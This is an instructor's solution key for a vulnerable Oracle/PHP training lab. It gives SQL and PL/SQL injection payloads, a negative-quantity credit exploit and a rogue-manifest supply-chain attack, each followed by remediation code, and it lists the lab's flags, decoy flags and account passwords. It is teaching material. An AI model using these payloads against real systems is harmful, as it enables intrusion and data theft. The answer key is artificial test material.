# 🔐 Solution Guide & Walkthrough – OracleSecLab
## Vulnerable Oracle Database Web Application Lab

> ⚠️ **CONFIDENTIAL INSTRUCTOR & EVALUATOR GUIDE:**  
> This document contains official exploitation walkthroughs, cryptographic assembly routines, and solution keys for the OracleSecLab training environment.

---

## 🚩 Flag Master List

| Challenge | Target Vulnerability | Official Flag Value | Endpoint / Origin |
|:---:|:---|:---|:---|
| **Flag 1** | Oracle UNION SQL Injection | `DBS401{SQL_1nj3ct10n_0r4cl3!}` | `search.php` (Fragmented: `FLAGS`, `AUDIT_LOGS`, `CONFIG_STORE`) |
| **Flag 2** | Insecure Business Logic (Negative Qty) | `DBS401{LOGIC_GURU_2024}` | `store.php` (Exam Leak Item, > 999,999 Credits) |
| **Flag 3** | Access Control & Supply Chain Poisoning | `DBS401{5upp1y_Ch41n_P0150n1ng_0912}` | `partner_config.php` + `admin.php?check_updates=1` |
| **Flag 4** | Oracle PL/SQL Injection (EXECUTE IMMEDIATE) | `DBS401{PL5QL_1nj3ct10n_D3f1n3r}` | `course_lookup.php` → `FN_COURSE_LOOKUP` → `PLSQL_VAULT` |

> With `RANDOMIZE_FLAGS=1` every instance generates its own flag values; the table above lists the default (static) flags only.

---

## 🎭 Decoy & Honeypot Flag Matrix

To challenge automated vulnerability scanners and enforce deep analytical reasoning, multiple honeypots are seeded across the database:

| Decoy Flag | Storage Location | Honeypot Objective |
|:---|:---|:---|
| `DBS401{FAKE_union_select_lol}` | `FAKE_FLAGS` table | Traps naive automated scanner UNION payloads |
| `DBS401{FAKE_IDOR_wrong_student}` | `FAKE_FLAGS` table, and Base64 in the `internal_note` of the enrollment `TXN-004-2024-S1` | Traps candidates brute-forcing arbitrary student IDs |
| `DBS401{FAKE_blind_wrong_key_xd}` | `ADMIN_SECRETS` (`key=oracle_flag_3_backup`) | Traps candidates attempting Blind SQLi on `secret_check.php` |
| `DBS401{FAKE_archived_flag_123}` | `FLAG_ARCHIVE` table | Traps players querying obvious-looking table names |
| `DBS401{FAKE_plsql_not_this_row}` | `PLSQL_VAULT` (`label=DECOY`) | Makes an unfiltered `SELECT secret_flag` fail in Challenge 4 |
| `DBS401{SECRET_BACKUP_FLAG}` in Base64 | `AUDIT_LOGS` (`action=SECRET_VAULT_ACCESS`) | Misleading entry next to the genuine Part B |
| `DBS401{FAKE_CONFIG_MARKER}` in Base64 | `CONFIG_STORE` (`config_key=sys_beta_marker`) | Misleading companion key in configuration storage |
| `SOME_FAKE_FLAG_HERE` in Base64 | `FLAGS` (`flag_code=FL_DECOY_B`) | Misleading active row in the primary flags table |

---

## ═══════════════════════════════════════════════
## VULNERABILITY 1 – Oracle UNION-Based SQL Injection
## ═══════════════════════════════════════════════

* **Vulnerability Difficulty:** Easy (Direct input concatenation)
* **Flag Extraction Complexity:** Very Hard (Fragmented across 3 tables with 3 different encodings)
* **Vulnerable Endpoint:** `GET /dbs401-oracle-app/search.php?q=KEYWORD`
* **Authentication Required:** Any authenticated account (`student1`, `teacher1`, `admin`)

---

### Step 1 – Confirming the Injection Point

Send a single quote to observe how the server handles it:
```http
GET /search.php?q=' HTTP/1.1
```
* **Response:** `"Search failed. Please check your input."` — the unbalanced quote breaks the SQL, confirming the input reaches the query. (Oracle exceptions are caught, so no stack trace leaks.)

The query wraps both `LIKE` conditions in parentheses:
`... WHERE (full_name LIKE '%<q>%' OR major LIKE '%<q>%') AND hidden_marker = 'NORMAL' AND ROWNUM <= 5`,
so a working payload closes the string **and** the parenthesis (`%')`) and comments out the rest (`--`). Confirm the breakout executes cleanly with a `UNION` that returns a constant row:
```http
GET /search.php?q=zzz%') UNION SELECT NULL,NULL,NULL FROM DUAL-- HTTP/1.1
```
* **Response:** no error. The injected `UNION` runs, so the breakout and the column count are correct (see Step 2).

---

### Step 2 – Determining Column Count & Types

Oracle requires strict data-type alignment in `UNION SELECT` operations and requires a table reference (typically `FROM DUAL`). Keep the `%')...--` breakout from Step 1.

Test column count using `NULL` placeholders:
```sql
zzz%') UNION SELECT NULL,NULL,NULL FROM DUAL--
```
* Three `NULL` values return without `ORA-01789`, establishing that the underlying query selects exactly **3 columns**.

Determine column data types:
```sql
zzz%') UNION SELECT 1,'test',NULL FROM DUAL--
```
* Returns valid row:
  * Column 1: `NUMBER` (maps to `student_id`)
  * Column 2: `VARCHAR2` (maps to `full_name`)
  * Column 3: `VARCHAR2` (maps to `major`)

---

### Step 3 – Oracle Metadata Enumeration

Extract the current database schema user:
```sql
zzz%') UNION SELECT 1,USER,NULL FROM DUAL--
```
* **Result:** `DBS401_USER`

Enumerate application tables using `USER_TABLES` and `ROWNUM`:
```sql
zzz%') UNION SELECT ROWNUM,table_name,NULL FROM USER_TABLES WHERE ROWNUM<=5--
```
* **Discovered Tables:** `USERS`, `STUDENTS`, `COURSES`, `ENROLLMENTS`, `AUDIT_LOGS`

Filter known tables using `NOT IN` to locate sensitive tables:
```sql
zzz%') UNION SELECT ROWNUM,table_name,NULL FROM USER_TABLES
WHERE table_name NOT IN ('USERS','STUDENTS','COURSES','ENROLLMENTS','AUDIT_LOGS')
  AND ROWNUM<=10--
```
* **Discovered Tables:** `FLAGS`, `ADMIN_SECRETS`, `CONFIG_STORE`, `FAKE_FLAGS`, `SYSTEM_HINTS`, `FLAG_ARCHIVE`, plus four portal tables without any flag (`NOTIFICATIONS`, `NOTIFICATION_READS`, `EXAMS`, `ATTENDANCE`)

> ⚠️ `FLAG_ARCHIVE` contains fake flag `DBS401{FAKE_archived_flag_123}`. Genuine flag fragments reside across `FLAGS`, `AUDIT_LOGS`, and `CONFIG_STORE`.

---

### Step 4 – Extracting Flag Part A from `FLAGS` (Hex Encoded)

```sql
zzz%') UNION SELECT 1,flag_part,flag_code FROM FLAGS WHERE flag_code='FL1_PART_A' AND is_active=1--
```
* **Raw Value:** `4442533430317B53514C5F`
* **Decoding (Hex to ASCII):**  
  `4442533430317B53514C5F` → **`DBS401{SQL_`**

---

### Step 5 – Extracting Flag Part B from `AUDIT_LOGS` (Reversed String)

```sql
zzz%') UNION SELECT log_id,metadata_note,action FROM AUDIT_LOGS WHERE action='SYSTEM_AUDIT_CHECK'--
```
* **Raw JSON String:**
  ```json
  {"sys_version":"v2.1","fragment":"_n01tc3jn1","note":"reverse_for_context","ref":"FLAG_COMPONENT_B"}
  ```
* **Decoding (String Reversal):**  
  `_n01tc3jn1` → **`1nj3ct10n_`**

---

### Step 6 – Extracting Flag Part C from `CONFIG_STORE` (Base64 Encoded)

```sql
zzz%') UNION SELECT 1,config_value,config_key FROM CONFIG_STORE WHERE config_key='sys_alpha_marker'--
```
* **Raw Value:** `MHI0Y2wzIX0=`
* **Decoding (Base64 Decode):**  
  `MHI0Y2wzIX0=` → **`0r4cl3!}`**

---

### Step 7 – Assembling Flag 1

```
Part A (Hex Decode):    DBS401{SQL_
Part B (Reversed):      1nj3ct10n_
Part C (Base64 Decode): 0r4cl3!}
─────────────────────────────────────────────
FLAG 1:                 DBS401{SQL_1nj3ct10n_0r4cl3!}
```

✅ **Official Flag 1:** `DBS401{SQL_1nj3ct10n_0r4cl3!}`

---

### Remediation & Patch

```php
// Vulnerable implementation (direct concatenation). Both LIKE clauses are
// wrapped in parentheses, which is why the breakout needs "%')" to escape:
$sql = "SELECT student_id, full_name, major FROM STUDENTS
        WHERE (full_name LIKE '%" . $keyword . "%' OR major LIKE '%" . $keyword . "%')
          AND hidden_marker = 'NORMAL' AND ROWNUM <= 5";

// Secure implementation (parameterized query with a bind variable):
$param = '%' . $keyword . '%';
$sql   = "SELECT student_id, full_name, major FROM STUDENTS
          WHERE (full_name LIKE :kw OR major LIKE :kw)
            AND hidden_marker = 'NORMAL' AND ROWNUM <= 5";
$stmt  = oci_parse($conn, $sql);
oci_bind_by_name($stmt, ':kw', $param);
oci_execute($stmt);
```

---

## ═══════════════════════════════════════════════
## VULNERABILITY 2 – Insecure Business Logic (Negative Quantity)
## ═══════════════════════════════════════════════

* **Vulnerability Difficulty:** Hard (Input boundary manipulation)
* **Flag Extraction Complexity:** Very Hard (Threshold unlock mechanism)
* **Vulnerable Endpoint:** `POST /dbs401-oracle-app/store.php`
* **Authentication Required:** Any student account (`student1`, `student2`, `student3`)

---

### Step 1 – Analyzing the Business Constraint

1. Authenticate as `student1` (`Student@123`).
2. Navigate to the Material Store at `store.php`.
3. Note current student balance: **150 Credits**.
4. The restricted item **"Exam Leak 2024 (CLASSIFIED)"** costs **999,999 Credits**. Direct purchase attempts are rejected with insufficient credit warnings.

---

### Step 2 – Exploiting the Arithmetic Inversion

In `store.php`, the server validates that the student possesses sufficient credits for the purchase (`$credits >= $cost`), but fails to ensure that `$quantity > 0`:

```text
cost        = quantity * unit_price
new_credits = current_credits - cost
```

If a negative quantity is supplied (e.g., `-20,000` units at `100` credits each):

```text
cost        = -20,000 * 100         = -2,000,000
new_credits = 150 - (-2,000,000)    = 2,000,150
```

Because subtracting a negative number is equivalent to addition (`credits - (-cost) = credits + cost`), the student's credit balance is artificially inflated by 2,000,000 credits.

Submit the manipulated request:
```bash
curl -s -X POST "http://127.0.0.1/dbs401-oracle-app/store.php" \
     -b "DBS401_SESSION=<COOKIE_VALUE>" \
     -d "buy=1&quantity=-20000"
```

* **Server Response:** `"Order processed. Credits adjusted by 2,000,000."` (the negative-quantity branch in `store.php`).
* Student credits now exceed **2,000,000 Credits**.

---

### Step 3 – Unlocking Flag 2

With a credit balance exceeding 999,999:
1. Reload `store.php`.
2. The card for **"Exam Leak 2024 (CLASSIFIED)"** automatically transitions to unlocked state, revealing Flag 2:

```text
FLAG: DBS401{LOGIC_GURU_2024}
```

✅ **Official Flag 2:** `DBS401{LOGIC_GURU_2024}`

---

### Remediation & Patch

```php
// Vulnerable Implementation:
$cost = $qty * $price;
if ($credits >= $cost) {
    $newCredits = $credits - $cost;
    // ...
}

// Secure Implementation (Strict Server-Side Positive Boundary):
if ($qty <= 0) {
    $msg = "Quantity must be a positive number.";
} elseif ($credits < $cost) {
    $msg = "Insufficient credits for this transaction.";
} else {
    $newCredits = $credits - $cost;
    // ...
}
```

---

## ═══════════════════════════════════════════════
## VULNERABILITY 3 – Supply Chain Poisoning via Broken Access Control
## ═══════════════════════════════════════════════

* **Vulnerability Difficulty:** Hard (Multi-step chained exploit)
* **Flag Extraction Complexity:** Very Hard (External rogue server + cryptographic half-flag assembly)
* **Reconnaissance Endpoint:** `search.php?q=...`
* **Configuration Endpoint:** `partner_config.php` (Broken Access Control)
* **Execution Trigger:** `admin.php?check_updates=1`
* **Authentication Required:** `student1` (to poison configuration); `admin` (to trigger execution).

---

### Step 1 – Reconnaissance via SQL Injection

Use the `search.php` injection to read `CONFIG_STORE`. The DDL blacklist rejects the literal word `UPDATE`, so enumerate the non-public rows instead of naming `update_url` directly:

```sql
zzz%') UNION SELECT 1,config_key,config_value FROM CONFIG_STORE WHERE is_public=0--
```

Then read the running version (a public row):
```sql
zzz%') UNION SELECT 1,config_value,config_key FROM CONFIG_STORE WHERE config_key='app_version'--
```

* **Discovered Configuration:**
  * `update_url`: `http://127.0.0.1:8081/manifest.json`
  * `app_version`: `3.1.0`

**Deduction:** When an administrator triggers an update check, the application performs a remote HTTP request to `update_url`. If the manifest reports a version higher than `3.1.0`, it processes the partner update payload.

---

### Step 2 – Identifying Broken Access Control in `partner_config.php`

Although `partner_config.php` is omitted from student navigation menus, the script is directly accessible to any authenticated session. The script displays an "(ADMIN ONLY)" notice, but **fails to enforce** `$_SESSION['role'] === 'admin'` prior to handling POST requests.

As a result, regular students can overwrite `CONFIG_STORE.update_url`.

---

### Step 3 – Hosting the Malicious Partner Manifest

The exploit requires an external HTTP server serving a poisoned `manifest.json`. The manifest must supply the **first hex half** of Flag 3, which `admin.php` will combine with its server-side secret suffix `FLAG3_LOCAL_HEX_SUFFIX`.

Port 8081 on the target is already taken by the lab's **baseline** partner server, which reports version `3.0.5` (below `APP_VERSION`, so pointing the lab back at it never triggers an update). Serve the rogue manifest from a different port the target can reach, e.g. **9000**:
```bash
mkdir -p /tmp/fake_partner
cat > /tmp/fake_partner/manifest.json << 'EOF'
{
  "version": "9.9.9",
  "status": "critical_security_patch",
  "checksum": "3b7f89c0de44",
  "flag_part": "4442533430317b3575707031795f436834"
}
EOF

# Start a lightweight HTTP listener on port 9000
cd /tmp/fake_partner
python3 -m http.server 9000 --bind 0.0.0.0
```

> With `RANDOMIZE_FLAGS=1` the first hex half differs per instance. Read the current value from the baseline manifest (`curl http://<target>:8081/manifest.json`) and copy its `flag_part` into the rogue manifest. `tools/exploit_flag3_local.py` does this automatically.

---

### Step 4 – Poisoning `update_url` via `partner_config.php`

Authenticate as `student1` and point `update_url` at the rogue manifest.

On a VM (attacker server on the same host as the target):
```bash
curl -s -X POST "http://127.0.0.1/dbs401-oracle-app/partner_config.php" \
     -b "DBS401_SESSION=<STUDENT_COOKIE>" \
     --data-urlencode "manifest_url=http://127.0.0.1:9000/manifest.json"
```

On Docker the target runs in a container, so reach the host via `host.docker.internal` (mapped by `extra_hosts` in `docker-compose.yml`) and use the mapped web port `8080`:
```bash
curl -s -X POST "http://127.0.0.1:8080/dbs401-oracle-app/partner_config.php" \
     -b "DBS401_SESSION=<STUDENT_COOKIE>" \
     --data-urlencode "manifest_url=http://host.docker.internal:9000/manifest.json"
```

* **Server Response:** `"Partner manifest URL updated successfully."`

---

### Step 5 – Triggering Update Processing as Administrator

Authenticate as `admin` (`Admin@DBS401!2024`) and trigger the update mechanism (use port `8080` on Docker):

```bash
curl -s "http://127.0.0.1/dbs401-oracle-app/admin.php?check_updates=1" \
     -b "DBS401_SESSION=<ADMIN_COOKIE>"
```

**Internal Server Execution Flow:**
1. `admin.php` queries `CONFIG_STORE.update_url` (now the rogue URL).
2. Server issues an HTTP GET request to the rogue manifest.
3. Verifies that `manifest.version` (`9.9.9`) > `APP_VERSION` (`3.1.0`).
4. Reads `manifest.flag_part` (`4442533430317b3575707031795f436834`).
5. Concatenates with server-side constant `FLAG3_LOCAL_HEX_SUFFIX`:
   `316e5f50303135306e316e675f303931327d`
6. Decodes complete hex string via `hex2bin()`.
7. Renders the decoded plaintext flag on the administrator interface.

---

### Step 6 – Assembling Flag 3

```
Manifest Hex Part:     4442533430317b3575707031795f436834
Server-Side Suffix:    316e5f50303135306e316e675f303931327d
────────────────────────────────────────────────────────────────────────
Full Hex String:       4442533430317b3575707031795f436834316e5f50303135306e316e675f303931327d
Hex Decoded:           DBS401{5upp1y_Ch41n_P0150n1ng_0912}
```

✅ **Official Flag 3:** `DBS401{5upp1y_Ch41n_P0150n1ng_0912}`

---

### Remediation & Patch

1. **Enforce Role-Based Access Control:** Restrict `partner_config.php` strictly to `admin` role sessions.
2. **Implement Destination Allowlist:** Validate update URLs against an approved enterprise CDN whitelist.
3. **Verify Cryptographic Signatures:** Require digital signatures (e.g. RSA-SHA256 or HMAC) on update manifests prior to parsing.

```php
// Enforce strict administrative authorization:
if (!isset($_SESSION['role']) || $_SESSION['role'] !== 'admin') {
    http_response_code(403);
    die("Access Denied: Administrative privileges required.");
}

// Enforce trusted origin allowlist:
$allowedManifestDomains = [
    'https://updates.fpt-portal.edu.vn/manifest.json',
    'https://cdn.oracle-sec-lab.internal/manifest.json'
];

if (!in_array($inputUrl, $allowedManifestDomains, true)) {
    die("Validation Error: Manifest URL origin is not in the approved repository allowlist.");
}
```

---

## ═══════════════════════════════════════════════
## VULNERABILITY 4 – Oracle PL/SQL Injection (EXECUTE IMMEDIATE)
## ═══════════════════════════════════════════════

**Flag:** `DBS401{PL5QL_1nj3ct10n_D3f1n3r}` (default; randomized when `RANDOMIZE_FLAGS=1`)
**Endpoint:** `course_lookup.php` → stored function `FN_COURSE_LOOKUP` → `PLSQL_VAULT` (schema `DBS401_VAULT`)

### The subtlety

`course_lookup.php` passes the course code as a **bind variable**:

```php
$sql  = "SELECT FN_COURSE_LOOKUP(:code) AS info FROM DUAL";
oci_bind_by_name($stmt, ':code', $code);   // looks safe...
```

…but the stored function concatenates that value into dynamic SQL:

```sql
v_sql := 'SELECT course_name FROM COURSES WHERE course_code = ''' || p_code || '''';
EXECUTE IMMEDIATE v_sql INTO v_result;     -- ...injection happens HERE
```

So parameterizing at the PHP boundary does **not** help — the flaw is in the
server-side PL/SQL. This is the key Oracle-specific lesson of the challenge.

The function also runs with **definer's rights**: the injected query executes
with the privileges of the function's owner, `DBS401_VAULT`. The web application
connects as `dbs401_user`, which has `EXECUTE` on the function and nothing else
in that schema. The injection in `search.php` (Vulnerability 1) therefore cannot
read `PLSQL_VAULT` directly, while the table is in reach from inside the function.
Inside the function, `USER_TABLES` lists the tables of `DBS401_VAULT`.

### Step 1 – Confirm injection

Normal use returns a course name:

```
course_lookup.php?code=DBS401        →  "Database Security"
```

Break out of the string literal to trigger a different code path:

```
course_lookup.php?code=DBS401' --    →  still resolves (comment swallows the trailing quote)
course_lookup.php?code=zzz' UNION SELECT banner FROM v$version--   → version string leaks
```

### Step 2 – Mind the single-row constraint and the decoy

The function uses `... INTO v_result`, so the final query must return **exactly
one row**. `PLSQL_VAULT` contains a `CHALLENGE_4` row and a `DECOY` row, so the
naive payload returns two rows and the function reports `TOO_MANY_ROWS`:

```
code=zzz' UNION SELECT secret_flag FROM PLSQL_VAULT--
  → "Ambiguous result (more than one row)."
```

### Step 3 – Extract Flag 4

Filter to the single real row:

```
code=zzz' UNION SELECT secret_flag FROM PLSQL_VAULT WHERE label='CHALLENGE_4'--
```

The "Course Name" field now shows **Flag 4**. (Enumerate labels first with
`... UNION SELECT label FROM PLSQL_VAULT WHERE ROWNUM=1--` if needed.)

### Remediation & Patch

Fix the stored program, not just the call site. The fixed function is in
[`secure_versions/course_lookup_secure.sql`](../secure_versions/course_lookup_secure.sql).
The lab does not install it, so run that file before opening
[`course_lookup_secure.php`](../secure_versions/course_lookup_secure.php):

```sql
-- Preferred: static SQL, no dynamic query built from user input
CREATE OR REPLACE FUNCTION FN_COURSE_LOOKUP_SECURE(p_code IN VARCHAR2)
  RETURN VARCHAR2
  AUTHID CURRENT_USER                  -- invoker's rights, see below
AS
  v_result VARCHAR2(4000);
BEGIN
  SELECT course_name INTO v_result FROM COURSES WHERE course_code = p_code;
  RETURN v_result;
EXCEPTION WHEN NO_DATA_FOUND THEN RETURN 'No course found for that code.';
END;
/

-- If dynamic SQL is unavoidable, BIND the value, never concatenate:
--   EXECUTE IMMEDIATE 'SELECT course_name FROM COURSES WHERE course_code = :c'
--     INTO v_result USING p_code;
```

With **invoker's rights** (`AUTHID CURRENT_USER`), injected SQL would only get the
caller's privileges. `dbs401_user` cannot read
`PLSQL_VAULT`, so the payload above would then fail.

---

## 📸 Demonstration Evidence Checklist

| Item | Expected Demonstration Artifact |
|:---:|:---|
| **1** | `search.php` answering a single quote with `"Search failed. Please check your input."`. |
| **2** | `search.php` column count determination using `%') UNION SELECT NULL,NULL,NULL FROM DUAL--`. |
| **3** | `USER_TABLES` enumeration revealing `FLAGS`, `AUDIT_LOGS`, and `CONFIG_STORE`. |
| **4** | Extraction of Flag 1 Part A from `FLAGS` (hex encoded). |
| **5** | Extraction of Flag 1 Part B from `AUDIT_LOGS` (reversed string). |
| **6** | Extraction of Flag 1 Part C from `CONFIG_STORE` (base64 encoded). |
| **7** | Execution of `python3 tools/decode_helper.py --assemble` producing complete Flag 1. |
| **8** | Initial `store.php` view displaying standard credit balance (150 Credits). |
| **9** | Submission of negative quantity (`-20,000`) and resultant balance increase (~2,000,000 Credits). |
| **10** | Unlocked "Exam Leak 2024" card revealing Flag 2. |
| **11** | Reconnaissance query extracting `update_url` and `app_version` from `CONFIG_STORE`. |
| **12** | Direct access to `partner_config.php` via standard `student1` session. |
| **13** | Successful redirection of `update_url` to attacker HTTP server on port 9000. |
| **14** | Triggering `admin.php?check_updates=1` resulting in complete Flag 3 disclosure. |
| **15** | `course_lookup.php` reporting an ambiguous result for the unfiltered `PLSQL_VAULT` payload. |
| **16** | The payload filtered to `label='CHALLENGE_4'` revealing Flag 4. |
| **17** | Demonstration of hardened defense mechanisms in `secure_versions/`. |

---

## 🔑 Pre-configured Test Accounts

| Username | Password | Assigned Role | Capabilities |
|:---|:---|:---:|:---|
| `admin` | `Admin@DBS401!2024` | **Admin** | System management, user CRUD, update trigger |
| `teacher1` | `Teacher@123` | **Teacher** | Faculty grading portal, student search |
| `student1` | `Student@123` | **Student** | Enrolled student (150 credits), store & course registration |
| `student2` | `Student@123` | **Student** | Enrolled student (50 credits) |
| `student3` | `Student@123` | **Student** | Enrolled student (200 credits) |

---

*OracleSecLab – Educational Penetration Testing Lab – Confidential Master Solution Key.*